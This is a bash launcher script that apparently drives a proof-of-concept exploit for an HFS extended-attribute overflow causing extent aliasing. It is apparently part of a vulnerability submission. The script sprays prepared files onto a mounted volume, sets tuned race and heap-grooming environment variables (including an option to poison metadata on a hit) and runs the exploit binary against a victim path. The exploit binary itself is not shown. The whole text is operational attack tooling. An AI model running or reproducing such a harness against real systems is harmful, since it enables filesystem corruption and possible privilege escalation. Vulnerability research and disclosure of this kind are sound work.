#!/usr/bin/env bash
set -euo pipefail

script_dir="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
submissions_dir="$(cd "$script_dir/.." && pwd)"
alias_poc="${HFSXATTR_ALIAS_POC:-$submissions_dir/build/hfs_xattr_overflow_extent_alias_poc}"
oldprep="${HFSXATTR_OLDFILE_PREP:-$submissions_dir/build/hfs_oldfile_prepare}"

if [ "$#" -lt 1 ] || [ "$#" -gt 3 ]; then
	echo "usage: $0 <mounted-hfs-dir> [victim-path] [xattr-name]" >&2
	exit 2
fi

mount_dir="$1"
victim="${2:-$mount_dir/victim}"
attr="${3:-user.rumpus131072}"
old_dir="$mount_dir/file_blobs"
new_dir="$mount_dir/new_meta"

if [ ! -x "$alias_poc" ] || [ ! -x "$oldprep" ]; then
	echo "missing HFS binaries; run: make -C $submissions_dir hfs" >&2
	exit 2
fi

mkdir -p "$old_dir" "$new_dir"
"$oldprep" "$old_dir" "${HFSXATTR_OLD_COUNT:-1024}" "${HFSXATTR_OLD_FILE_SIZE:-4096}"

env \
	HFSXATTR_METADATA_OLD_NOCACHE=1 \
	HFSXATTR_METADATA_SETXATTR=1 \
	HFSXATTR_METADATA_XATTR_LEN="${HFSXATTR_NEW_XATTR_LEN:-192}" \
	HFSXATTR_METADATA_CLOSE_CREATED=1 \
	HFSXATTR_METADATA_SAMPLE_EVERY="${HFSXATTR_SAMPLE_EVERY:-5800}" \
	HFSXATTR_METADATA_UNLINK_OLD_BEFORE_CLOSE=1 \
	HFSXATTR_POISON_METADATA_ON_HIT="${HFSXATTR_POISON_ON_HIT:-0}" \
	"$alias_poc" "$victim" "$attr" "$old_dir" "$new_dir" \
	"${HFSXATTR_ALIAS_OLD_COUNT:-1024}" "${HFSXATTR_ALIAS_CREATE_COUNT:-5900}"
